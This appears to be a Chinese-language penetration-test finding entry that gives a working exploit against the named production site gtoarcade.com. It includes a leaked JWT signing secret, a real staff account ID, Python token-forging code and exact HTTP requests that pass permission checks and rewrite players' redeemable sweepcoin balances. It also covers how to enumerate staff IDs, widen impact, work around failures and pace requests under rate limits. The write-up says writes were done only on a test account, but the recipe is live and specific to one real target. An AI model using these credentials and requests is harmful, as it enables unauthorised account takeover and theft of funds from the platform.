# gtoarcade.com 伪造 REDEMPTION_LEAD 员工 JWT 越权调用 /api/v1/user/update-balance 任意改写玩家 SC 可赎回余额

## 与前置条目的关系
前置能力见条目 `gtoarcade-jwt-hs256-weak-secret-offline-crack-token-forgery`（生产 JWT HS256 弱密钥 `dgfdfg` 离线恢复 + 任意 24 位 hex `_id` 伪造 token，Bearer 冒充）。本条是它的**员工侧落地**：被冒充 `_id` 为员工账号时，其真实 DB 角色权限随伪造 token 全量生效——把「认证绕过+读面」升级为「越权写资金面」。前置条目里"若被冒充的 _id 是员工，其权限随之生效"在本条得到写面实测证明。

## 关键认知（复用时最值钱的三条）
1. 服务端**按 token._id 回读 DB 解析真实角色/权限**，claims.role 不参与鉴权 → 冒充员工 = 拥有该员工全部权限，写接口同样放行（不只读面）。
2. **permissionGrants 静态对照不可用于否定写权限**：实测该 REDEMPTION_LEAD 的 grants 里并没有 users.balance.edit / users.edit，但对应权限守卫照样通过（守卫按角色→权限映射判定，grants 字段不全、非权威）。判权限的唯一可靠方式是零副作用探针实测。
3. redeemableSweepCoins = 可赎回余额，直接对应提现额度 → 对任意玩家 0→N 的写原语等价于未授权充值，配合出款审批链即造成实际资金损失。

## 前置条件
1. 生产 JWT HS256 签名密钥（本目标 `dgfdfg`；离线恢复方法见前置条目）。
2. 任一具备目标权限的员工 `_id`（24 位 hex）。本例 REDEMPTION_LEAD：`67cee208299350a1e0384b1b`。员工 _id 获取途径：GET /api/v1/withdrawal-requests/admin/all 响应里 approvals.support/lead.userId（只读枚举，实测得 8 个员工 id）；单笔提现单的 metadata 里也带审批人 userId。
3. 目标玩家 `_id` + 注册邮箱（自建/授权测试号；**严禁对真实玩家执行写操作**）。

## 步骤 0：生成伪造员工 token
```python
import jwt, time
secret = "dgfdfg"  # 目标特定；换目标先按前置条目离线恢复
now = int(time.time())
claims = {"_id": "67cee208299350a1e0384b1b",
          "email": "", "name": {"first": "", "middle": "", "last": ""},
          "role": "USER",   # 任意值均可；服务端按 _id 回读 DB 定权限
          "iat": now, "exp": now + 86400}
open("forged_lead.txt", "w").write(jwt.encode(claims, secret, algorithm="HS256"))
```

## 步骤 1：认证判据
```
GET /api/v1/user HTTP/2
Host: gtoarcade.com
Authorization: Bearer <伪造token>
```
→ HTTP 200 且 `data.role=REDEMPTION_LEAD` ⇒ 伪造 token 被生产认证接受，并映射到该员工真实 DB 权限。

## 步骤 2：权限守卫探针（零副作用，务必先做这步）
```
PUT /api/v1/user/update-balance/000000000000000000000000 HTTP/2
Host: gtoarcade.com
Authorization: Bearer <伪造token>
Content-Type: application/json

{"userId":"000000000000000000000000","walletBalance":0,"sweepCoins":0,"redeemableSweepCoins":0,"adminNote":"qa-rbac-probe"}
```
→ HTTP 404 `{"statusCode":404,"success":false,"message":"Wallet not found"}` ⇒ **已通过 users.balance.edit 守卫**（404 来自业务层"钱包不存在"，零写入副作用）。
对照（守卫未过的样子）：HTTP 403 `{"errors":[{"permission":["users.balance.edit"]}],"message":"You don't have permission: Adjust player balances."}` ⇒ 该员工 _id 无此权限，回前置条件 2 换一个员工 _id 再探。

## 步骤 3：记录目标玩家基线
```
GET /api/v1/user/balances?page=1&limit=10&search=<玩家邮箱>&field=name&direction=asc HTTP/2
Authorization: Bearer <伪造token>
```
→ 记录 sweepCoins / redeemableSweepCoins / walletBalance（本次自建号基线三者全 0）。

## 步骤 4：写入（仅对自建/授权测试号执行）
```
PUT /api/v1/user/update-balance/<playerId> HTTP/2
Host: gtoarcade.com
Authorization: Bearer <伪造token>
Content-Type: application/json

{"userId":"<playerId>","redeemableSweepCoins":50,"adminNote":"QA authorized payout-chain verification - test account credit"}
```
→ HTTP 200 `{"statusCode":200,"success":true,"data":{},"message":"Updated user balance successfully"}`

## 步骤 5：回读验证（0→50 即 PoC 闭环）
同步骤 3 → 目标用户 `"sweepCoins":0,"redeemableSweepCoins":50,"walletBalance":0`，写入生效。

## 同身份附加守卫实测（扩大影响面时用）
- PUT /api/v1/user-management/000…0 → 404 `"User not found"` ⇒ 通过 **users.edit** 守卫。
- POST /api/v1/admin/affiliates/000…0/approve → 404 `"Affiliate application not found"` ⇒ 通过 **affiliates.edit** 守卫。

## 失败时的常见原因
- 401 `invalid signature`：密钥不对或环境不同（prod 与 staging-new 密钥实测不同）。
- 403 且 errors[].permission=[X]：该员工 _id 不具备权限 X —— 不要用 permissionGrants 静态对照做否定判断，直接换员工 _id 实测。
- 404 `Wallet not found` / `User not found`：守卫已过、目标 id 不存在 ⇒ 零副作用探针成功，不是失败。
- 生产有限速：请求间隔 ≥3s（实测 3.3s 稳定），过快触发限流。

## 证据锚点（2026-11-05，task#31 finding_id=180）
本机（macOS）Python urllib 直连生产 https://gtoarcade.com/api/v1，每请求间隔 ≥3.3s，产物 data/tasks/31/i4789/。全程仅对自建测试号（qa37981793796195@fldubai.com / _id 6aeb290c119c7488d4611c6d）执行写操作；权限探针用全零 id，零副作用。